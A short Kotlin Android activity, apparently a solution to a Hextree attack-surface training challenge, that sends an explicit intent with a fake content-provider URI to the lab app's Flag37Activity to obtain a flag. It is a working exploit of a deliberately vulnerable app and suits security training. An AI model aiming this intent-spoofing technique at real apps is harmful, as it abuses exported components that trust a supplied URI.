package com.example.gghhj

import android.app.Activity
import android.content.ComponentName
import android.content.Intent
import android.net.Uri
import android.os.Bundle
import android.util.Log
import android.widget.Button

class Flag37 : Activity() {

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        val uri = Uri.parse("content://fakefileprovider/file")

        val intent = Intent().apply {
            component = ComponentName(
                "io.hextree.attacksurface",
                "io.hextree.attacksurface.activities.Flag37Activity"
            )
            data = uri
            addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
        }

        Log.i("Flag37Exploit", "Launching Flag37Activity with $uri")
        startActivity(intent)
    }
}
